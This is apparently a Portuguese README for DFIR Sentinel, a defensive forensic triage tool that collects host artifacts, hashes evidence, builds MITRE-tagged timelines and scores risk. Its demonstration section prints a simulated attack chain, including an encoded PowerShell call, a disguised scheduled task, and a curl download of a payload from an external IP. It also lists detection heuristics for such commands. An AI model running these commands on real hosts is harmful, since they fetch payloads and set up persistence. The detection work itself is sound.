<div align="center">

# 🛡️ DFIR Sentinel
### Incident Response & Forensic Triage Platform

*Coleta, preserva, correlaciona e classifica evidências de um host potencialmente comprometido — com rastreabilidade forense e testes reproduzíveis.*

**Autor:** Flaudimar Souza

![Tests](https://img.shields.io/badge/tests-19%20passing-brightgreen)
![Python](https://img.shields.io/badge/python-3.11%20%7C%203.12-blue)
![Platform](https://img.shields.io/badge/platform-Windows%20%7C%20Linux%20%7C%20macOS-lightgrey)
![License](https://img.shields.io/badge/license-MIT-informational)

</div>

---

## Índice

- [O que é](#o-que-é)
- [Por que este projeto existe](#por-que-este-projeto-existe)
- [Arquitetura](#arquitetura)
- [Módulos](#módulos)
- [Instalação](#instalação)
- [Uso](#uso)
- [Estrutura de um caso](#estrutura-de-um-caso)
- [Demonstração: detectando uma cadeia de ataque](#demonstração-detectando-uma-cadeia-de-ataque)
- [Testes](#testes)
- [Estrutura do repositório](#estrutura-do-repositório)
- [Roadmap](#roadmap)
- [Referências](#referências)

---

## O que é

O DFIR Sentinel não é um script que lista processos. É uma **plataforma de triagem forense (DFIR)** que cobre o ciclo completo de resposta a incidentes em um host: da coleta de artefatos até a classificação de risco, passando por integridade de evidências, normalização em linha do tempo, extração de indicadores de comprometimento (IOCs) e correlação de eventos.

```
coleta → preservação → normalização → correlação → classificação → evidência → conclusão de triagem
```

O design segue os princípios de forense integrada à resposta a incidentes descritos no **NIST SP 800-86**, que trata arquivos, sistema operacional, tráfego de rede e aplicações como fontes de um mesmo processo investigativo. A ordem e o tratamento da coleta respeitam a volatilidade dos artefatos (**RFC 3227**).

## Por que este projeto existe

Já existem excelentes ferramentas que resolvem partes deste problema — coletores como o Velociraptor, frameworks de timeline como o Plaso/log2timeline, motores de detecção baseados em YARA/Sigma. O DFIR Sentinel não pretende substituí-las.

O diferencial é a **combinação autoral** de disciplinas que normalmente vivem em ferramentas separadas, integradas em um único pipeline coerente, com rigor forense do início ao fim:

| Módulo | Função |
|---|---|
| **Collector** | Coleta multiplataforma de processos e rede (Windows/Linux/macOS via `psutil`) |
| **Evidence Integrity** | Hashing SHA-256, manifest e chain of custody — prova de que a evidência não foi alterada |
| **Super Timeline** | Normalização de artefatos heterogêneos em uma linha do tempo única, com tagging MITRE ATT&CK |
| **IOC Engine** | Extração, normalização e deduplicação de indicadores (IP, domínio, URL, hash) |
| **Correlation Engine** | Cruzamento de eventos, IOCs e cadeias processo↔rede em findings |
| **Risk Scoring** | Pontuação 0–100 com metodologia transparente e auditável |
| **MITRE ATT&CK Mapping** | Técnicas identificadas diretamente na timeline |
| **CI/CD** | Testes automatizados a cada push, incluindo verificação de integridade forense |

## Arquitetura

```
                         INCIDENT
                            │
                            ▼
                    TRIAGE CONTROLLER (main.py)
                            │
              ┌─────────────┼─────────────┐
              ▼             ▼             ▼
          PROCESSES      NETWORK      (futuro: filesystem,
              │             │           auth, event logs)
              └─────────────┼─────────────┘
                            ▼
                       COLLECTION
                            │
                            ▼
                 INTEGRITY / HASHING
              (manifest + chain of custody)
                            │
                            ▼
                     NORMALIZATION
              ┌─────────────┼─────────────┐
              ▼             ▼             ▼
          TIMELINE         IOCs      (futuro: PERSISTENCE
        (MITRE tags)   (extração/                dedicada)
                        dedupe)
              └─────────────┼─────────────┘
                            ▼
                   CORRELATION ENGINE
                    (findings + cadeias)
                            │
                            ▼
                      RISK SCORING
                (0–100, LOW → CRITICAL)
                            │
                            ▼
                  INCIDENT REPORT (futuro)
```

## Módulos

### 🔎 Collector — multiplataforma

`collector/processes/multi.py` e `collector/network/multi.py` usam [`psutil`](https://github.com/giampaolo/psutil) como camada de abstração sobre as APIs nativas de cada sistema operacional. O mesmo código coleta processos e conexões de rede em **Windows, Linux e macOS**, sem parsers dedicados por SO.

Cada processo é registrado com seu horário real de criação (`create_time`), essencial para a Super Timeline. Cada conexão de rede inclui o PID responsável, permitindo correlação direta com os processos coletados.

> Também estão disponíveis `collector/processes/linux.py` e `collector/network/linux.py`: implementações sem dependências externas, lendo diretamente de `/proc`, para ambientes onde instalar pacotes não é viável.

### 🔐 Evidence Integrity

O núcleo de credibilidade forense do projeto:

- **`evidence/hashing.py`** — SHA-256 de cada artefato coletado
- **`evidence/manifest.py`** — registro estruturado por caso: origem, timestamp de coleta, tamanho, hash e collector responsável
- **`evidence/chain_of_custody.py`** — log **append-only** (JSON Lines) de toda ação sobre uma evidência (coleta, análise, exportação), com operador e timestamp
- **`evidence/validation.py`** — recalcula os hashes e compara com o manifest, provando (ou refutando) que a evidência permanece íntegra

```json
{
  "artifact": "processes/processes.json",
  "source": "psutil (processes)",
  "collection_time": "2026-08-15T23:29:24Z",
  "size": 6698,
  "sha256": "33cbd9336f2e7f33...",
  "collector": "collector.processes.multi",
  "case_id": "CASE-2026-0815-9f74"
}
```

### 🕐 Super Timeline

`timeline/normalizer.py` define um schema unificado de evento (`Event`) e aplica heurísticas de **tagging MITRE ATT&CK** a processos suspeitos — PowerShell ofuscado, criação de scheduled task, mimikatz, transferência de ferramentas via `curl`/`wget`, entre outros.

`timeline/correlator.py` junta eventos de todas as fontes disponíveis e ordena cronologicamente. `timeline/exporters.py` exporta em JSON (para o pipeline interno) e CSV no estilo super timeline, compatível com fluxos de trabalho DFIR existentes (log2timeline/plaso).

```
[2026-08-15T09:03:11Z] process  sev=high   mitre=['T1059.001'] :: powershell.exe (pid=5102)
[2026-08-15T09:04:02Z] process  sev=medium mitre=['T1053']     :: schtasks.exe (pid=5140)
[2026-08-15T09:04:30Z] process  sev=medium mitre=['T1105']     :: curl.exe (pid=5201)
[2026-08-15T09:04:31Z] network  sev=low    mitre=[]             :: 10.0.0.5 -> 203.0.113.77:443 (pid=5201)
```

### 🔬 IOC Engine

`ioc/extract.py` identifica IPs externos, domínios, URLs e hashes (MD5/SHA-1/SHA-256) — mas **apenas em campos estruturados relevantes** (linha de comando, executável, endereço remoto), nunca no JSON bruto inteiro. Isso evita o erro comum de confundir metadados do próprio collector (nomes de módulo, caminhos de arquivo) com indicadores reais.

`ioc/deduplicate.py` funde indicadores repetidos preservando todas as fontes onde cada um foi visto — um IOC visto em múltiplas fontes pesa mais na correlação. `ioc/reputation.py` aplica checagem heurística local (sem depender de API externa) para reduzir ruído de ambientes de laboratório.

### 🧩 Correlation Engine + Risk Scoring

As regras vivem como **dados** em `correlation/rules/rules.py`, não espalhadas em `if`s — adicionar uma regra nova não exige tocar no engine. `correlation/engine.py` aplica essas regras sobre a timeline e os IOCs, e ainda tenta montar cadeias (`RULE-PROCESS-NETWORK-CHAIN`): um processo suspeito cujo PID também aparece em uma conexão de rede vira um finding de maior confiança do que os dois eventos isolados.

`correlation/scoring.py` converte os findings em um **risk score de 0 a 100**, com diminishing returns (soma amortecida por raiz quadrada, para que muitos achados de baixo peso não superem artificialmente poucos achados de alto peso) e nível qualitativo: `LOW` / `MEDIUM` / `HIGH` / `CRITICAL`.

## Instalação

```bash
git clone <seu-repositório>
cd dfir-sentinel
pip install -r requirements.txt
```

Requer Python 3.11+. Dependências: `psutil` (coleta multiplataforma) e `pytest` (testes).

## Uso

```bash
# Executa uma coleta real no host atual e roda o pipeline completo
# (coleta → integridade → timeline → IOCs → correlação → risk score)
python main.py --operator "Seu Nome"
```

Saída:

```
[*] Executando collector: collector.processes.multi
[*] Executando collector: collector.network.multi
[*] Construindo Super Timeline...
[*] Extraindo IOCs...
[*] Correlacionando eventos e calculando risk score...

[+] Caso criado: CASE-2026-0815-9f74
[+] Artefatos coletados: 2
[+] Eventos na timeline: 54
[+] IOCs únicos: 1
[+] Findings: 1
[+] Risk score: 32/100 (MEDIUM)
```

## Estrutura de um caso

Cada execução gera um caso completo e autocontido em `cases/CASE-<data>-<id>/`:

```
cases/CASE-2026-0815-9f74/
├── case.json                       # metadados do caso e do host
├── processes/processes.json        # artefato bruto: processos coletados
├── network/network.json            # artefato bruto: conexões coletadas
├── timeline/
│   ├── timeline.json                # Super Timeline normalizada, com tags MITRE
│   └── timeline.csv                 # mesma timeline, formato super timeline / plaso
├── iocs/
│   └── iocs.json                    # IOCs extraídos, deduplicados, com contagem de fontes
├── correlation/
│   ├── findings.json                # findings do Correlation Engine, com evidência anexada
│   └── risk_score.json              # score final + regras que contribuíram
└── evidence/
    ├── manifest.json                # hash SHA-256 + metadados de cada artefato
    └── chain-of-custody.jsonl       # log append-only de toda ação sobre a evidência
```

## Demonstração: detectando uma cadeia de ataque

Para validar o pipeline além do que a máquina de desenvolvimento naturalmente gera, simulei artefatos de um host Windows comprometido: um documento do Word abre um PowerShell com comando codificado, que cria uma scheduled task de persistência e baixa um payload de um IP externo, que então estabelece uma conexão de saída.

**Timeline gerada, já com tagging MITRE automático:**

```
[09:03:00] process  sev=low    mitre=[]              winword.exe (pid=4821)
[09:03:11] process  sev=high   mitre=['T1059.001']   powershell.exe -EncodedCommand ... (pid=5102)
[09:04:02] process  sev=medium mitre=['T1053']        schtasks /create /tn WindowsUpdateHelper (pid=5140)
[09:04:30] process  sev=medium mitre=['T1105']        curl.exe -o update.exe http://203.0.113.77/... (pid=5201)
[09:04:31] network  sev=low    mitre=[]              10.0.0.5:51221 -> 203.0.113.77:443 (pid=5201)
```

**Findings produzidos pelo Correlation Engine:**

| Regra | Descrição | Peso |
|---|---|---|
| `RULE-MITRE-EXEC` | Técnica de execução (TA0002) identificada | 20 |
| `RULE-MITRE-PERSISTENCE` | Técnica de persistência (TA0003) identificada | 25 |
| `RULE-MITRE-C2` | Indícios de C2 / transferência de ferramentas | 20 |
| `RULE-EXTERNAL-IOC` | IOC externo presente no caso | 10 |
| `RULE-PROCESS-NETWORK-CHAIN` | Processo suspeito com conexão de rede associada (mesmo PID) | 15 |

**Resultado final:**

```json
{
  "score": 95,
  "level": "CRITICAL",
  "finding_count": 5,
  "contributing_rules": [
    "RULE-MITRE-EXEC",
    "RULE-MITRE-PERSISTENCE",
    "RULE-MITRE-C2",
    "RULE-EXTERNAL-IOC",
    "RULE-PROCESS-NETWORK-CHAIN"
  ]
}
```

O pipeline reconstruiu corretamente a cadeia completa de ataque — execução → persistência → transferência de ferramenta → C2 — a partir de artefatos brutos, sem nenhuma regra escrita especificamente para este cenário.

## Testes

```bash
python -m pytest tests/ -v
```

19 testes cobrindo:

- **`tests/forensic/`** — integridade de evidência: manifest correto, validação passa quando o artefato está íntegro, validação **falha corretamente** quando o artefato é adulterado após a coleta, chain of custody registra a ação de coleta
- **`tests/unit/`** — tagging MITRE (processo benigno não gera técnica; PowerShell codificado, scheduled task, mimikatz e ingress tool transfer são classificados corretamente), extração de IOCs (IP externo capturado, IP privado ignorado, nomes de arquivo **não** confundidos com domínio, hash SHA-256 capturado, deduplicação funde múltiplas fontes), risk scoring (zero findings = score zero, findings múltiplos aumentam o score, score nunca ultrapassa 100)

CI (GitHub Actions) roda a suite inteira a cada push/PR, com um workflow dedicado (`integrity.yml`) apenas para os testes forenses — a garantia mais crítica do projeto.

## Estrutura do repositório

```
dfir-sentinel/
├── collector/
│   ├── processes/       multi.py (psutil) + linux.py (sem dependências)
│   ├── network/         multi.py (psutil) + linux.py (sem dependências)
│   └── persistence/ authentication/ browsers/ malware/ anomalies/   [planejado]
├── evidence/             hashing, manifest, chain_of_custody, validation
├── timeline/             normalizer, parser, correlator, exporters
├── ioc/                  extract, normalize, deduplicate, reputation
├── correlation/          engine, scoring, rules/
├── reporting/            [planejado] relatórios técnico/executivo
├── dashboards/web/       [planejado]
├── schemas/              [planejado] JSON Schema dos artefatos
├── lab/scenarios/        [planejado] cenários simulados como fixtures
├── tests/                forensic/, unit/, integration/, fixtures/
├── docs/                 methodology/, architecture/, evidence/, ...
├── .github/workflows/    tests.yml, integrity.yml
├── main.py               CLI de orquestração
└── requirements.txt
```

## Roadmap

- [ ] **Reporting** — relatórios técnico (`technical.html`) e executivo (`executive.html`) gerados a partir de `findings.json` + `risk_score.json`
- [ ] **Reproducible Lab** — formalizar cenários de ataque (como o demonstrado acima) como fixtures versionadas em `lab/scenarios/`, com resultado esperado, para regressão automática
- [ ] **Dashboard** — visualização web do caso (risco, timeline, IOCs)
- [ ] Collectors dedicados: persistência (registro/cron), autenticação, browsers
- [ ] Ampliar cobertura de técnicas MITRE ATT&CK mapeadas

## Referências

- [NIST SP 800-86](https://csrc.nist.gov/pubs/sp/800/86/final) — *Guide to Integrating Forensic Techniques into Incident Response*
- [RFC 3227](https://www.rfc-editor.org/rfc/rfc3227) — *Guidelines for Evidence Collection and Archiving*
- [MITRE ATT&CK Framework](https://attack.mitre.org/)

---

<div align="center">

Feito por **Flaudimar Souza** — contribuições e sugestões são bem-vindas via Issues/PRs.

</div>
